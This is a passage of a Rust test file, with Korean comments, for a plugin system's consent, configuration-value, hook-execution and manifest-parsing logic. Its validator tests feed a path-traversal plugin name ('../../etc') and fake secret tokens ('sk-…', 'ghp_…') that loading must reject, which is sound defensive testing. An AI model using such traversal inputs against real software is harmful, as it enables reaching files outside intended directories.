        }),
    );

    let before = load_all(&g);
    let p = before.needs_consent.first().expect("적재됐어야 한다");
    consent::grant(&g, p).unwrap();
    assert_eq!(load_all(&g).active.len(), 1, "허용 직후인데 안 켜졌다");

    // 훅을 두 번 태운다.
    let out = super::delivery::Outbound::new();
    for _ in 0..2 {
        let plugin = load_all(&g)
            .active
            .into_iter()
            .next()
            .expect("동의가 풀렸다 — 훅이 만든 파일이 지문을 바꿨다(BUG-279 의 증상)");
        crate::plugins::runtime::Delivery::deliver(
            &out,
            &plugin,
            first_action(&plugin),
            &probe_event(),
            &json!({ "hello": "world" }),
            &Default::default(),
        )
        .unwrap();
    }

    // 두 번 다 돌았으니 로그에 두 줄이 쌓여 있어야 한다 — "동의는 살아 있는데
    // 실은 아무 일도 안 했다" 를 가른다. DEV-425: 상대 경로는 길드 루트에 떨어진다 —
    // 길드 루트는 지문 대상이 아니므로 동의가 살아 있다(BUG-279 가 안 돌아왔다).
    let log = std::fs::read_to_string(g.join("out.log")).unwrap();
    assert_eq!(
        log.matches("hello").count(),
        2,
        "훅이 두 번 안 돌았다: {log}"
    );

    // 코드 폴더는 손대지 않았다.
    let pdir = plugins_dir(&g).join("audit");
    assert!(
        !pdir.join("out.log").exists(),
        "훅의 출력이 코드 폴더에 생겼다 — 지문이 바뀐다"
    );
    assert_eq!(
        folder_fingerprint(&pdir).len(),
        0,
        "코드 폴더에 정의 파일 말고 무언가 생겼다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 코드 폴더는 `OPENGUILD_PLUGIN_DIR` 로 알려준다 — 작업 디렉터리(DEV-425: 길드 루트)가
/// 그곳이 아니므로, 이게 없으면 `desktop-notify` 처럼 옆 파일을 부르는
/// 플러그인이 통째로 못 돈다.
#[test]
fn the_hook_is_told_where_its_code_lives() {
    if !crate::test_env::have_sh() {
        return;
    }
    let _guard = env_lock();
    let home = fresh_tmp("plugindir-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("plugindir");
    write_plugin(
        &g,
        "sibling",
        json!({
            "name": "sibling",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "run": { "command": "sh",
                                 // 옆 파일을 코드 폴더에서 부른다.
                                 "args": ["-c", "sh \"$OPENGUILD_PLUGIN_DIR/hello.sh\" > said.txt"],
                                 "timeout_ms": 5000 } }
        }),
    );
    let pdir = plugins_dir(&g).join("sibling");
    std::fs::write(pdir.join("hello.sh"), "echo 안녕\n").unwrap();

    let p = load_all(&g).needs_consent.into_iter().next().unwrap();
    consent::grant(&g, &p).unwrap();
    let p = load_all(&g).active.into_iter().next().unwrap();
    crate::plugins::runtime::Delivery::deliver(
        &super::delivery::Outbound::new(),
        &p,
        first_action(&p),
        &probe_event(),
        &json!({}),
        &Default::default(),
    )
    .unwrap();

    assert_eq!(
        std::fs::read_to_string(g.join("said.txt")).unwrap().trim(),
        "안녕",
        "옆 파일을 못 불렀다 — OPENGUILD_PLUGIN_DIR 가 코드 폴더를 안 가리킨다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// `name` 은 동의 파일의 키이자 데이터 폴더 이름이 된다. 경로 조각이 될 수
/// 없는 값은 적재에서 막는다 — 정의는 git 으로 남의 기계에 간다.
#[test]
fn a_name_that_is_a_path_is_rejected() {
    for bad in ["../../etc", "a/b", "..", "."] {
        let mut d = post_def();
        d.name = bad.into();
        assert!(
            validate(&d).is_err(),
            "경로가 될 수 있는 이름이 통과했다: {bad}"
        );
    }
}

/// 이름이 같은 다른 길드의 데이터가 안 섞인다 — 폴더 이름이 경로 전체를
/// 반영해야 한다.
#[test]
fn two_guilds_with_the_same_folder_name_get_different_data_dirs() {
    let _guard = env_lock();
    let home = fresh_tmp("datakey-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let a = fresh_tmp("datakey-a").join("work");
    let b = fresh_tmp("datakey-b").join("work");
    std::fs::create_dir_all(&a).unwrap();
    std::fs::create_dir_all(&b).unwrap();
    assert_eq!(a.file_name(), b.file_name(), "전제가 틀렸다");
    assert_ne!(
        crate::plugins::data_dir(&a, "p").unwrap(),
        crate::plugins::data_dir(&b, "p").unwrap()
    );
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&home);
}

// ── REQ-021: 설정값 — 선언 · 저장 · 스크립트에서 사용 ──────

fn telegram_def() -> serde_json::Value {
    json!({
        "name": "tg",
        "on": ["quest.created", "quest.status_changed", "comment.added"],
        "scope": ["cli"],
        "inputs": [
            { "key": "BOT_TOKEN", "label": "봇 토큰", "secret": true },
            { "key": "ON_CREATED", "label": "퀘스트 생성 알림",
              "type": "checkbox", "default": true },
            { "key": "ON_COMMENT", "label": "댓글 알림",
              "type": "checkbox", "default": false },
            { "key": "INTERVAL", "label": "전송 주기", "type": "select",
              "default": "now",
              "options": [ { "value": "now", "label": "즉시" },
                           { "value": "5m",  "label": "5분" } ] }
        ],
        "action": { "post": { "url": "https://api.telegram.org/bot${BOT_TOKEN}/send" } }
    })
}

/// **세 조각이 실제로 이어지는가** — 정의가 선언하고, 저장한 값이,
/// 스크립트에 변수로 도착한다. 어느 한 곳만 봐도 이어진 걸 확인 못 한다.
#[test]
fn a_saved_value_reaches_the_script_as_a_variable() {
    let _guard = env_lock();
    let home = fresh_tmp("cfg-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("cfg");
    write_plugin(&g, "tg", telegram_def());
    let pdir = plugins_dir(&g).join("tg");
    std::fs::write(
        pdir.join("t.rhai"),
        r#"fn h(e) {
             if e.event == "quest.created" && config("ON_CREATED") { send("out", 1) }
             if e.event == "comment.added" && config("ON_COMMENT") { send("out", 2) }
           }"#,
    )
    .unwrap();
    let mut def = telegram_def();
    def["script"] = json!("t.rhai");
    write_plugin(&g, "tg", def);

    let p = load_all(&g).needs_consent.into_iter().next().unwrap();
    let sc = p.compiled.as_deref().expect("스크립트가 컴파일됐어야 한다");

    // 기본값 그대로 — 생성은 보내고 댓글은 안 보낸다.
    let cfg = |g: &std::path::Path, p: &Plugin| {
        crate::plugins::values::resolve(g, &p.def)
            .into_iter()
            .filter_map(|(k, r)| r.value.map(|v| (k, v)))
            .collect::<std::collections::BTreeMap<_, _>>()
    };
    let created = crate::events::Event {
        name: "quest.created",
        ..probe_event()
    };
    let commented = crate::events::Event {
        name: "comment.added",
        ..probe_event()
    };
    assert_eq!(
        sc.call_handler("h", &created, &cfg(&g, &p)).unwrap().len(),
        1
    );
    assert!(
        sc.call_handler("h", &commented, &cfg(&g, &p))
            .unwrap()
            .is_empty()
    );

    // 사용자가 화면에서 댓글 알림을 켠다.
    crate::plugins::values::set(&g, "tg", "ON_COMMENT", Some(json!(true))).unwrap();
    assert_eq!(
        sc.call_handler("h", &commented, &cfg(&g, &p))
            .unwrap()
            .len(),
        1,
        "체크박스를 켰는데 스크립트가 못 봤다 — 세 조각 중 하나가 끊겼다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 체크박스는 **bool 로** 온다. 문자열 `"true"` 면 `if config(k)` 가 안 돈다 —
/// rhai 는 문자열을 조건으로 못 쓴다.
#[test]
fn config_keeps_its_type() {
    let _guard = env_lock();
    let home = fresh_tmp("cfgtype-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("cfgtype");
    let mut d = telegram_def();
    d["inputs"][3] = json!({ "key": "LIMIT", "type": "number", "default": 5 });
    write_plugin(&g, "tg", d);

    let p = load_all(&g).needs_consent.into_iter().next().unwrap();
    let r = crate::plugins::values::resolve(&g, &p.def);
    assert_eq!(r["ON_CREATED"].value, Some(json!(true)));
    assert!(r["LIMIT"].value.as_ref().unwrap().is_number());

    // 치환 쪽은 문자열이다 — url 에 `true` 가 들어가야지 `"true"` 면 안 된다.
    assert_eq!(r["ON_CREATED"].as_str().as_deref(), Some("true"));

    // **환경변수 경로가 진짜 시험 대상이다.** 환경변수는 문자열뿐이라, 선언한
    // 형으로 바꿔 주지 않으면 체크박스에 `"false"` 라는 **참인 문자열**이 들어가
    // `if config(k)` 가 항상 참이 된다. 기본값 경로만 보면 이걸 못 잡는다.
    unsafe { std::env::set_var("ON_COMMENT", "false") };
    unsafe { std::env::set_var("LIMIT", "12") };
    let r = crate::plugins::values::resolve(&g, &p.def);
    assert_eq!(
        r["ON_COMMENT"].value,
        Some(json!(false)),
        "환경변수의 \"false\" 가 bool 로 안 바뀌었다"
    );
    assert!(
        r["LIMIT"].value.as_ref().unwrap().is_number(),
        "환경변수의 숫자가 문자열로 남았다"
    );
    unsafe { std::env::remove_var("ON_COMMENT") };
    unsafe { std::env::remove_var("LIMIT") };

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 해석 순서 — 저장값 → 환경변수 → 기본값. 환경변수 칸이 "모든 길드 공통"
/// 자리 노릇을 한다.
#[test]
fn stored_beats_env_beats_default() {
    let _guard = env_lock();
    let home = fresh_tmp("cfgorder-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("cfgorder");
    write_plugin(&g, "tg", telegram_def());
    let p = load_all(&g).needs_consent.into_iter().next().unwrap();

    // 아무것도 없으면 기본값.
    let r = crate::plugins::values::resolve(&g, &p.def);
    assert_eq!(
        r["INTERVAL"].source,
        crate::plugins::values::Source::Default
    );
    assert_eq!(
        r["BOT_TOKEN"].source,
        crate::plugins::values::Source::Missing
    );

    // 환경변수가 기본값을 이긴다.
    unsafe { std::env::set_var("INTERVAL", "5m") };
    let r = crate::plugins::values::resolve(&g, &p.def);
    assert_eq!(r["INTERVAL"].as_str().as_deref(), Some("5m"));
    assert_eq!(r["INTERVAL"].source, crate::plugins::values::Source::Env);

    // 저장값이 환경변수를 이긴다.
    crate::plugins::values::set(&g, "tg", "INTERVAL", Some(json!("now"))).unwrap();
    let r = crate::plugins::values::resolve(&g, &p.def);
    assert_eq!(r["INTERVAL"].as_str().as_deref(), Some("now"));
    assert_eq!(r["INTERVAL"].source, crate::plugins::values::Source::Stored);

    unsafe { std::env::remove_var("INTERVAL") };
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 같은 플러그인이 길드마다 다른 값을 갖는다 — 알릴 방이 프로젝트마다 다르다.
#[test]
fn values_are_per_guild() {
    let _guard = env_lock();
    let home = fresh_tmp("cfgguild-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let a = fresh_tmp("cfgguild-a");
    let b = fresh_tmp("cfgguild-b");
    crate::plugins::values::set(&a, "tg", "CHAT", Some(json!("방A"))).unwrap();
    crate::plugins::values::set(&b, "tg", "CHAT", Some(json!("방B"))).unwrap();
    assert_eq!(
        crate::plugins::values::stored(&a, "tg")["CHAT"],
        json!("방A")
    );
    assert_eq!(
        crate::plugins::values::stored(&b, "tg")["CHAT"],
        json!("방B")
    );
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&a);
    let _ = std::fs::remove_dir_all(&b);
    let _ = std::fs::remove_dir_all(&home);
}

/// **값을 바꿔도 동의가 안 풀린다.** 토큰을 갱신할 때마다 재동의면 못 쓴다.
/// 반대로 `inputs` 선언이 바뀌면 풀려야 한다 — 요구하는 값이 달라진 것이다.
#[test]
fn changing_a_value_does_not_revoke_consent() {
    let _guard = env_lock();
    let home = fresh_tmp("cfgconsent-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("cfgconsent");
    write_plugin(&g, "tg", telegram_def());
    let p = load_all(&g).needs_consent.into_iter().next().unwrap();
    consent::grant(&g, &p).unwrap();
    assert_eq!(load_all(&g).active.len(), 1);

    crate::plugins::values::set(&g, "tg", "BOT_TOKEN", Some(json!("새-토큰"))).unwrap();
    assert_eq!(
        load_all(&g).active.len(),
        1,
        "값을 바꿨다고 동의가 풀렸다 — 토큰 갱신마다 재동의가 된다"
    );

    // 선언이 바뀌면 다시 묻는다.
    let mut d = telegram_def();
    d["inputs"].as_array_mut().unwrap().push(json!({
        "key": "NEW_ONE", "label": "새 값"
    }));
    write_plugin(&g, "tg", d);
    assert_eq!(
        load_all(&g).active.len(),
        0,
        "요구하는 값이 늘었는데 다시 안 물었다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 값 파일은 소유자만 읽는다(0600). 평문으로 토큰이 들어 있다.
#[cfg(unix)]
#[test]
fn the_value_file_is_not_world_readable() {
    use std::os::unix::fs::PermissionsExt;
    let _guard = env_lock();
    let home = fresh_tmp("cfgperm-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("cfgperm");
    crate::plugins::values::set(&g, "tg", "BOT_TOKEN", Some(json!("비밀"))).unwrap();
    let mode = std::fs::metadata(crate::plugins::values::path().unwrap())
        .unwrap()
        .permissions()
        .mode()
        & 0o777;
    assert_eq!(mode, 0o600, "권한이 {mode:o} — 같은 기계의 남이 읽는다");
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 화면에서 드러날 잘못은 적재에서 잡는다.
#[test]
fn broken_input_declarations_are_caught_at_load() {
    let cases: Vec<(&str, serde_json::Value)> = vec![
        (
            "선택지 없는 select",
            json!([{ "key": "A", "type": "select" }]),
        ),
        (
            "options 에 없는 default",
            json!([{ "key": "A", "type": "select", "default": "z",
                     "options": [{ "value": "a" }] }]),
        ),
        (
            "select 가 아닌데 options",
            json!([{ "key": "A", "options": [{ "value": "a" }] }]),
        ),
        (
            "checkbox 인데 default 가 bool 이 아님",
            json!([{ "key": "A", "type": "checkbox", "default": "yes" }]),
        ),
        ("빈 key", json!([{ "key": "  " }])),
        ("키에 못 쓰는 문자", json!([{ "key": "A B" }])),
        (
            "겹치는 key",
            json!([{ "key": "A" }, { "key": "A", "label": "또" }]),
        ),
    ];
    for (why, inputs) in cases {
        let mut d = post_def();
        d.inputs = serde_json::from_value(inputs).unwrap();
        assert!(validate(&d).is_err(), "통과하면 안 된다: {why}");
    }
}

/// `help` 에 예시랍시고 진짜 토큰을 적는 사고가 제일 흔하다.
#[test]
fn a_secret_in_an_input_help_is_rejected() {
    let mut d = post_def();
    d.inputs = vec![Input {
        key: "TOKEN".into(),
        label: None,
        input_type: InputType::Text,
        help: Some("예: sk-ABCDEFGHIJKLMNOPQRSTUVWXYZ0123".into()),
        secret: true,
        default: None,
        options: Vec::new(),
    }];
    let e = validate(&d).unwrap_err().to_string();
    assert!(e.contains("help"), "{e}");
}

/// 선언이 없으면 직렬화에 안 나타난다 — 이 필드가 생긴 것만으로 기존 동의가
/// 전부 무효가 되면 안 된다([[REQ-020]] 과 같은 이유).
#[test]
fn absent_inputs_do_not_change_the_fingerprint() {
    let d = post_def();
    let json = serde_json::to_value(&d).unwrap();
    assert!(json.get("inputs").is_none(), "{json}");
}

/// **안내문은 이름 때문에 거부되면 안 된다.**
///
/// `inputs.TELEGRAM_BOT_TOKEN.help` 는 필드 이름에 `token` 이 들어간다. 비밀값
/// 검사의 "이름이 비밀을 뜻하면 값도 환경변수 참조여야 한다" 규칙을 산문에도
/// 걸면, "봇 토큰은 @BotFather 에게 받습니다" 라는 **안내문이 통째로 거부된다.**
/// 배포하는 텔레그램 예제를 쓰다 실제로 밟았다 — [[DEV-380]] 에서 `task-runner`
/// 가 `sk-` 를 품어 거부되던 것과 같은 계열의 오탐이다.
#[test]
fn help_text_is_not_rejected_just_because_the_key_says_token() {
    let mut d = post_def();
    d.inputs = vec![Input {
        key: "TELEGRAM_BOT_TOKEN".into(),
        label: Some("봇 토큰".into()),
        input_type: InputType::Text,
        help: Some("텔레그램에서 @BotFather 에게 /newbot 하면 받습니다.".into()),
        secret: true,
        default: None,
        options: Vec::new(),
    }];
    assert!(
        validate(&d).is_ok(),
        "평범한 안내문이 거부됐다: {:?}",
        validate(&d).unwrap_err().to_string()
    );

    // 그래도 **진짜 토큰**은 막는다 — 접두사 검사는 그대로다.
    d.inputs[0].help = Some("예: sk-ABCDEFGHIJKLMNOPQRSTUVWXYZ0123".into());
    assert!(validate(&d).is_err(), "help 안의 진짜 키가 통과했다");
}

/// **선언 안 하고 쓰기만 한 값도 입력란이 생긴다.**
///
/// admin 이 배포 예제의 옛 사본에서 봤다("입력창 안보인다"). 그 정의는 url 에서
/// `${TELEGRAM_BOT_TOKEN}` 을 쓰는데 `inputs` 를 안 적었다 — 안 그리면 값을
/// 넣을 자리가 화면 어디에도 없어서 **그 플러그인은 영영 못 돈다.**
/// 이 기능이 생기기 전에 쓴 정의는 전부 이 상태다.
#[test]
fn a_referenced_but_undeclared_value_still_gets_an_input() {
    let mut d = def(Action::Post {
        url: "https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage".into(),
        headers: [(
            "Authorization".to_string(),
            "Bearer ${HOOK_TOKEN}".to_string(),
        )]
        .into_iter()
        .collect(),
        body_env: [("chat_id".to_string(), "TELEGRAM_CHAT_ID".to_string())]
            .into_iter()
            .collect(),
        timeout_ms: None,
    });
    assert!(d.inputs.is_empty(), "전제: 아무것도 선언 안 했다");

    let eff = d.effective_inputs();
    let keys: Vec<&str> = eff.iter().map(|i| i.key.as_str()).collect();
    assert!(keys.contains(&"TELEGRAM_BOT_TOKEN"), "{keys:?}");
    assert!(
        keys.contains(&"HOOK_TOKEN"),
        "헤더의 참조를 놓쳤다: {keys:?}"
    );
    assert!(
        keys.contains(&"TELEGRAM_CHAT_ID"),
        "body_env 는 `${{}}` 문법이 아니라 값이 곧 이름이다: {keys:?}"
    );

    // 이름이 비밀을 뜻하면 가린다 — 붙여넣은 토큰이 평문으로 보이면 안 된다.
    let tok = eff.iter().find(|i| i.key == "TELEGRAM_BOT_TOKEN").unwrap();
    assert!(tok.secret, "TOKEN 이 들어간 이름인데 안 가렸다");
    let chat = eff.iter().find(|i| i.key == "TELEGRAM_CHAT_ID").unwrap();
    assert!(!chat.secret, "CHAT_ID 는 비밀이 아니다");

    // 선언이 있으면 그쪽이 이긴다 — 지어낸 것이 라벨을 덮으면 안 된다.
    d.inputs = vec![Input {
        key: "TELEGRAM_BOT_TOKEN".into(),
        label: Some("봇 토큰".into()),
        input_type: InputType::Text,
        help: None,
        secret: true,
        default: None,
        options: Vec::new(),
    }];
    let eff = d.effective_inputs();
    assert_eq!(
        eff.iter().filter(|i| i.key == "TELEGRAM_BOT_TOKEN").count(),
        1,
        "선언한 것과 지어낸 것이 둘 다 생겼다"
    );
    assert_eq!(eff[0].label(), "봇 토큰");
}

/// 코어가 채우는 경로는 사용자에게 물을 값이 아니다([[BUG-279]]).
#[test]
fn core_provided_paths_are_not_asked_for() {
    if !crate::test_env::have_sh() {
        return;
    }
    let d = def(Action::Run {
        command: "sh".into(),
        args: vec!["${OPENGUILD_PLUGIN_DIR}/hook.sh".into(), "${MY_KEY}".into()],
        timeout_ms: None,
        os: Default::default(),
    });
    let eff = d.effective_inputs();
    let keys: Vec<&str> = eff.iter().map(|i| i.key.as_str()).collect();
    assert!(!keys.contains(&"OPENGUILD_PLUGIN_DIR"), "{keys:?}");
    assert!(keys.contains(&"MY_KEY"), "{keys:?}");
}

// ── BUG-294: 운영체제별 run 명령 ──

fn run_with_windows(windows_args: &[&str]) -> PluginDef {
    serde_json::from_value(to_new_shape(json!({
        "name": "cross", "on": ["quest.created"], "scope": ["cli"],
        "action": { "run": {
            "command": "sh", "args": ["${OPENGUILD_PLUGIN_DIR}/hook.sh"],
            "windows": { "command": "powershell", "args": windows_args }
        } }
    })))
    .unwrap()
}

/// 이 기계의 OS 에 적힌 것이 있으면 그것을, 없으면 기본 명령을 띄운다.
#[test]
fn run_picks_the_command_for_this_os() {
    let d = run_with_windows(&["-File", "${OPENGUILD_PLUGIN_DIR}/hook.ps1"]);
    let (cmd, args) = def_action(&d).run_command().unwrap();
    if cfg!(windows) {
        assert_eq!(cmd, "powershell");
        assert_eq!(args[0], "-File");
    } else {
        assert_eq!(cmd, "sh", "Windows 용이 다른 OS 에서 골라졌다");
        assert_eq!(args.len(), 1);
    }
    assert!(validate(&d).is_ok());
    // post 는 띄울 명령이 없다.
    let p = def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    assert!(def_action(&p).run_command().is_none());
}

/// OS 별 명령이 **없으면 직렬화에 안 나타난다** — 동의 지문이 정의를 통째로 담으므로, 나타나면
/// 이 필드가 생긴 것만으로 기존 동의가 전부 풀린다.
#[test]
fn a_run_without_os_commands_serializes_as_before() {
    if !crate::test_env::have_sh() {
        return;
    }
    let d = def(Action::Run {
        command: "sh".into(),
        args: vec!["hook.sh".into()],
        timeout_ms: None,
        os: Default::default(),
    });
    let v = serde_json::to_value(def_action(&d)).unwrap();
    assert_eq!(
        v,
        json!({ "run": { "command": "sh", "args": ["hook.sh"] } })
    );
    // 있으면 그대로 왕복한다.
    let w = run_with_windows(&["-File", "x.ps1"]);
    let back: PluginDef = serde_json::from_value(serde_json::to_value(&w).unwrap()).unwrap();
    assert_eq!(back, w);
}

/// 다른 OS 것도 검증한다 — git 에 올라가는 것은 정의 전체다. 키 리터럴은 거절하고,
/// 환경변수 참조는 입력으로 잡는다(이 기계에서 안 쓰는 OS 것이어도).
#[test]
fn os_specific_commands_are_validated_everywhere() {
    let bad = run_with_windows(&["-Token", "ghp_xxxxxxxxxxxxxxxx"]);
    let e = validate(&bad).unwrap_err().to_string();
    assert!(e.contains("windows.args[1]"), "{e}");
    let refs = run_with_windows(&["-File", "${WIN_ONLY_DIR}/hook.ps1"]);
    let keys: Vec<String> = refs.effective_inputs().into_iter().map(|i| i.key).collect();
    assert!(keys.contains(&"WIN_ONLY_DIR".to_string()), "{keys:?}");
}

/// BUG-294: 옛 빌드가 Windows 에서 `\\?\` 를 붙여 적어 둔 소스도 읽힌다 — 훅에는 뗀 경로로
/// 넘어가고, 같은 폴더를 다시 더해도 소스가 늘지 않으며, 다음에 쓸 때 파일도 고쳐진다.
#[test]
fn a_source_recorded_with_a_verbatim_prefix_still_works() {
    use super::sources;
    let _guard = env_lock();
    let home = fresh_tmp("verb-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("verb-guild");
    let src = fresh_tmp("verb-src");
    // BUG-347: 윈도우의 `canonicalize` 는 이미 `\\?\` 를 붙여 준다 — 떼고 나서 한 번만 붙인다(안 떼면
    // `\\?\\\?\C:\…` 이 되어 시험이 옛 기록이 아니라 깨진 기록을 시험한다).
    let dir = std::path::PathBuf::from(crate::recents::strip_verbatim_prefix(
        &std::fs::canonicalize(&src).unwrap().to_string_lossy(),
    ));
    std::fs::write(
        dir.join(MANIFEST),
        manifest_text(json!({
            "name": "old-one", "on": ["quest.created"], "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/x" } }
        })),
    )
    .unwrap();
    let raw = format!(r"\\?\{}", dir.display());
    let key = crate::recents::normalize_abs(&g);
    std::fs::write(
        sources::path().unwrap(),
        serde_json::to_string(&json!({
            "sources": { "old": raw },
            "used": { key: [{ "source": "old", "folder": "." }] }
        }))
        .unwrap(),
    )
    .unwrap();

    let l = load_for(&g, Scope::Cli);
    assert_eq!(
        names(&l),
        vec!["old-one"],
        "옛 기록의 소스가 안 실렸다: {:?}",
        l.errors
    );
    assert!(
        !l.needs_consent[0]
            .dir
            .to_string_lossy()
            .starts_with(r"\\?\")
    );
    // 같은 폴더를 다시 더하면 옛 소스를 알아본다.
    assert_eq!(sources::add_source(&g, &src, None).unwrap(), "old");
    // 다음 쓰기(이미 쓰는 것을 또 쓰기 — 멱등)에서 파일도 고쳐진다.
    sources::use_plugin(&g, "old", ".").unwrap();
    let written = std::fs::read_to_string(sources::path().unwrap()).unwrap();
    assert!(!written.contains(r"\\?\"), "{written}");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    for d in [&g, &src, &home] {
        let _ = std::fs::remove_dir_all(d);
    }
}

// ── DEV-403: plugin.toml 과 줄 단위 핸들러 ──────────────────

fn parse(src: &str) -> Result<PluginDef, String> {
    parse_def(src).map_err(|e| e.to_string())
}

const BASE: &str = r#"
name  = "t"
scope = ["cli"]
scripts = ["main.rhai"]

[actions.out.post]
    url = "https://x.test"
"#;

/// 사람이 쓰는 모양 그대로 읽힌다 — 들여쓰기·주석·한 플러그인에 액션 줄과 스크립트 줄.
#[test]
fn a_toml_definition_with_mixed_lines_reads_as_written() {
    let d = parse(&format!(
        r#"{BASE}
# 주석도 된다
[[handlers]]
    id     = "바로"
    post   = ["quest.created"]
    action = "out"

[[handlers]]
    id   = "스크립트"
    post = ["comment.added", "quest.*"]
    call = "on_comment"

[[handlers]]
    pre  = ["quest.deleted"]
    [handlers.action.run]
        command = "sh"
        args    = ["-c", "cat"]
"#
    ))
    .unwrap();
    assert_eq!(d.handlers.len(), 3);
    assert_eq!(d.handlers[0].id.as_deref(), Some("바로"));
    assert!(matches!(d.handlers[0].action, Some(ActionRef::Named(ref n)) if n == "out"));
    assert_eq!(d.handlers[1].call.as_deref(), Some("on_comment"));
    assert!(matches!(
        d.handlers[2].action,
        Some(ActionRef::Inline(Action::Run { .. }))
    ));
    assert_eq!(d.handlers[2].label(2), "3번째 줄");
    assert_eq!(
        d.subscriptions(),
        vec![
            "quest.created",
            "comment.added",
            "quest.*",
            "pre:quest.deleted"
        ]
    );
    use crate::events::Phase;
    assert!(d.handlers[1].wants("quest.status_changed", Phase::Post));
    assert!(!d.handlers[1].wants("quest.status_changed", Phase::Pre));
    assert!(d.handlers[2].wants("quest.deleted", Phase::Pre));
    assert!(!d.handlers[2].wants("quest.deleted", Phase::Post));
}

/// 줄마다 "언제" 하나, "무엇" 하나 — 어기면 이유와 함께 거절.
#[test]
fn each_line_needs_exactly_one_when_and_one_what() {
    let cases = [
        ("[[handlers]]\ncall = \"h\"", "언제"),
        (
            "[[handlers]]\npost = [\"quest.created\"]\npre = [\"quest.deleted\"]\ncall = \"h\"",
            "같이",
        ),
        ("[[handlers]]\npost = [\"quest.created\"]", "무엇"),
        (
            "[[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\naction = \"out\"",
            "같이",
        ),
        (
            "[[handlers]]\npost = [\"quest.created\"]\naction = \"nope\"",
            "nope",
        ),
        (
            "[[handlers]]\nid = \"a\"\npost = [\"quest.created\"]\naction = \"out\"\n[[handlers]]\nid = \"a\"\npost = [\"quest.created\"]\naction = \"out\"",
            "겹",
        ),
        (
            "[[handlers]]\npost = [\"quest.creted\"]\naction = \"out\"",
            "quest.creted",
        ),
        (
            "[[handlers]]\npre = [\"campaign.created\"]\naction = \"out\"",
            "pre",
        ),
    ];
    for (lines, want) in cases {
        let e = parse(&format!("{BASE}\n{lines}\n")).unwrap_err();
        assert!(e.contains(want), "{lines}\n→ {e}");
    }
    // 줄이 하나도 없으면 안 된다.
    let e = parse(BASE).unwrap_err();
    assert!(e.contains("handlers"), "{e}");
    // 스크립트 없이 함수를 부를 수 없다.
    let e = parse(
        "name = \"t\"\nscope = [\"cli\"]\n[[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\n",
    )
    .unwrap_err();
    assert!(e.contains("scripts"), "{e}");
}

/// 모르는 칸은 조용히 무시하지 않는다 — `handler` 같은 오타, 옛 `on`/`action`.
#[test]
fn unknown_keys_are_refused_not_ignored() {
    let e = parse(&format!(
        "{BASE}\n[[handlers]]\npost = [\"quest.created\"]\naction = \"out\"\nwhne = 1\n"
    ))
    .unwrap_err();
    assert!(e.contains("whne"), "{e}");
    let e = parse(
        "name = \"t\"\nscope = [\"cli\"]\non = [\"quest.created\"]\n[action.post]\nurl = \"https://x.test\"\n",
    )
    .unwrap_err();
    assert!(e.contains("on") || e.contains("action"), "{e}");
}

/// 줄이 부르는 함수가 스크립트에 없으면 **적재 때** 걸린다. 옛 plugin.json 만 있는 폴더는
/// 조용히 사라지지 않고 옮기라고 알린다.
#[test]
fn a_missing_function_and_a_leftover_plugin_json_are_reported() {
    let _guard = env_lock();
    let home = fresh_tmp("t403-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("t403");
    write_plugin(&g, "ai-notify", with_script(&["cli"], "t.rhai"));
    write_script(
        &g,
        "ai-notify",
        "t.rhai",
        r#"fn other(e) { send("out", e) }"#,
    );
    let old = plugins_dir(&g).join("legacy");
    std::fs::create_dir_all(&old).unwrap();
    std::fs::write(old.join(OLD_MANIFEST), "{}").unwrap();

    let l = load_all(&g);
    assert!(l.active.is_empty() && l.needs_consent.is_empty());
    let msgs: Vec<String> = l.errors.iter().map(|(_, m)| m.clone()).collect();
    assert_eq!(msgs.len(), 2, "{msgs:?}");
    assert!(msgs.iter().any(|m| m.contains("`h`")), "{msgs:?}");
    assert!(msgs.iter().any(|m| m.contains("plugin.toml")), "{msgs:?}");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 비밀값 검사는 이름 붙인 동작과 줄에 적은 동작 **모두**를 본다. 동작 이름에 token 이
/// 들어 있다고 멀쩡한 url 이 걸리지는 않는다.
#[test]
